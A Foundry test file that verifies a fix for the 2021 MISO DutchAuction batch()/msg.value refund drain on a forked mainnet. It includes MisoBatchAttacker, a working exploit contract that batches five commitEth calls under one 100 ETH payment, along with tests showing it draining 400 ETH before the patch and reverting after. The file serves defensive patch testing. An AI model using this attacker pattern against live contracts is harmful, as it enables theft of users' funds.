// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the MISO DutchAuction batch()/msg.value refund drain (2021).
//
// The fix (patch/fix.diff): commitEth() ends with
//     require(marketStatus.commitmentsTotal <= address(this).balance, ...)
// which is Sushi's own post-incident commit bef1abc (sushiswap/miso #15). A refund can then
// never be paid out of ETH that is owed to committers.
//
// DutchAuction 0x4c4564… is an EIP-1167 clone of the implementation 0x364b7e…, so the patch is
// etched over the implementation. patch/runtime/<address>.hex is the patched source compiled with
// the on-chain contract's exact compiler settings by crypto-training's
// scripts/build-poc-patch.mjs; it is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2021-09-Sushimiso_exp --match-path test/Sushimiso_patch.sol -vv

interface IDutchAuction {
    function commitEth(address payable _beneficiary, bool readAndAgreed) external payable;
    function batch(bytes[] calldata calls, bool revertOnFail)
        external
        payable
        returns (bool[] memory successes, bytes[] memory results);
    function marketStatus() external view returns (uint128 commitmentsTotal, bool finalized, bool usePointList);
    function commitments(address) external view returns (uint256);
    function calculateCommitment(uint256 _commitment) external view returns (uint256);
}

IDutchAuction constant AUCTION = IDutchAuction(0x4c4564a1FE775D97297F9e3Dc2e762e0Ed5Dda0e); // clone (storage)
address constant IMPLEMENTATION = 0x364B7E2d5B11b9D2016D232fA271D89d5E6065f1; // batch/commitEth code

/// The DeFiHackLabs attack from test/Sushimiso_exp.sol (inline in ContractTest there), moved into
/// its own contract so it can run against both versions: 5 x commitEth(self, true) in one batch,
/// 100 ETH attached once.
contract MisoBatchAttacker {
    function run() external payable {
        bytes memory payload =
            abi.encodePacked(AUCTION.commitEth.selector, uint256(uint160(address(this))), uint256(uint8(0x01)));
        bytes[] memory data = new bytes[](5);
        for (uint256 i = 0; i < 5; i++) {
            data[i] = payload;
        }
        AUCTION.batch{value: 100 ether}(data, true);
    }

    receive() external payable {}
}

contract SushimisoPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x364b7e2d5b11b9d2016d232fa271d89d5e6065f1.hex";
    uint256 constant MARKET_STATUS_SLOT = 8; // uint128 commitmentsTotal | bool finalized | bool usePointList

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 13_038_771);
        vm.label(address(AUCTION), "DutchAuction (clone)");
        vm.label(IMPLEMENTATION, "DutchAuction impl");
    }

    function _applyPatch() internal {
        vm.etch(IMPLEMENTATION, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _logState(string memory tag) internal {
        (uint128 total,,) = AUCTION.marketStatus();
        emit log_named_string("state", tag);
        emit log_named_decimal_uint("  auction ETH balance", address(AUCTION).balance, 18);
        emit log_named_decimal_uint("  commitmentsTotal", total, 18);
    }

    /// Control: on the original code one 100 ETH batch pays out 500 ETH; the auction loses 400 ETH.
    function test_vulnerable_batchRefundDrainsAuction() public {
        _logState("before");
        uint256 auctionBefore = address(AUCTION).balance;
        MisoBatchAttacker attacker = new MisoBatchAttacker();
        vm.deal(address(this), 100 ether);
        attacker.run{value: 100 ether}();
        _logState("after");
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        assertEq(address(attacker).balance, 500 ether, "five full refunds of one msg.value");
        assertEq(auctionBefore - address(AUCTION).balance, 400 ether, "auction drained by 400 ETH");
        (uint128 total,,) = AUCTION.marketStatus();
        assertLt(address(AUCTION).balance, total, "committed ETH is no longer backed");
    }

    /// The same attack against the patched code reverts; the auction keeps every wei.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 auctionBefore = address(AUCTION).balance;
        (uint128 totalBefore,,) = AUCTION.marketStatus();
        MisoBatchAttacker attacker = new MisoBatchAttacker();
        vm.deal(address(this), 100 ether);
        vm.expectRevert(bytes("DutchAuction: The committed ETH exceeds the balance"));
        attacker.run{value: 100 ether}();
        (uint128 totalAfter,,) = AUCTION.marketStatus();
        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: auction ETH", address(AUCTION).balance, 18);
        assertEq(address(attacker).balance, 0, "attacker keeps no refund");
        assertEq(address(this).balance, 100 ether, "the 100 ETH stake comes back with the revert");
        assertEq(address(AUCTION).balance, auctionBefore, "auction balance untouched");
        assertEq(totalAfter, totalBefore, "commitments untouched");
    }

    /// Honest over-payment on the full auction is still refunded in full, directly and via batch().
    function test_patched_overpaymentRefundStillWorks() public {
        _applyPatch();
        address payable alice = payable(makeAddr("alice"));
        vm.deal(alice, 30 ether);
        uint256 auctionBefore = address(AUCTION).balance;
        assertEq(AUCTION.calculateCommitment(10 ether), 0, "auction is full at the fork block");

        vm.prank(alice);
        AUCTION.commitEth{value: 10 ether}(alice, true);
        assertEq(alice.balance, 30 ether, "direct commit refunded in full");

        bytes[] memory one = new bytes[](1);
        one[0] = abi.encodeWithSelector(AUCTION.commitEth.selector, alice, true);
        vm.prank(alice);
        AUCTION.batch{value: 10 ether}(one, true);
        assertEq(alice.balance, 30 ether, "single-call batch refunded in full");
        assertEq(address(AUCTION).balance, auctionBefore, "auction balance unchanged");
    }

    /// A partial commit (some ETH committed, the rest refunded) still works on the patched code.
    function test_patched_partialCommitAndRefund() public {
        _applyPatch();
        // Free ~50 ETH of headroom by lowering commitmentsTotal (keeps the finalized/usePointList bits).
        // The clearing price depends on commitmentsTotal, so the exact headroom is read back below.
        bytes32 raw = vm.load(address(AUCTION), bytes32(MARKET_STATUS_SLOT));
        (uint128 total,, bool usePointList) = AUCTION.marketStatus();
        assertFalse(usePointList, "no point list at the fork block");
        uint256 lowered = uint256(total) - 50 ether;
        vm.store(
            address(AUCTION),
            bytes32(MARKET_STATUS_SLOT),
            bytes32((uint256(raw) & ~uint256(type(uint128).max)) | lowered)
        );
        (uint128 check,,) = AUCTION.marketStatus();
        assertEq(check, lowered);
        uint256 headroom = AUCTION.calculateCommitment(80 ether);
        assertGt(headroom, 0, "some headroom");
        assertLt(headroom, 80 ether, "less than the payment: part is refunded");
        emit log_named_decimal_uint("headroom", headroom, 18);

        address payable alice = payable(makeAddr("alice"));
        vm.deal(alice, 80 ether);
        uint256 auctionBefore = address(AUCTION).balance;
        vm.prank(alice);
        AUCTION.commitEth{value: 80 ether}(alice, true);

        (uint128 totalAfter,,) = AUCTION.marketStatus();
        assertEq(AUCTION.commitments(alice), headroom, "headroom committed");
        assertEq(alice.balance, 80 ether - headroom, "the rest refunded");
        assertEq(totalAfter, lowered + headroom, "commitmentsTotal grows by the commitment");
        assertEq(address(AUCTION).balance, auctionBefore + headroom, "auction holds the new commitment");
    }

    receive() external payable {}
}
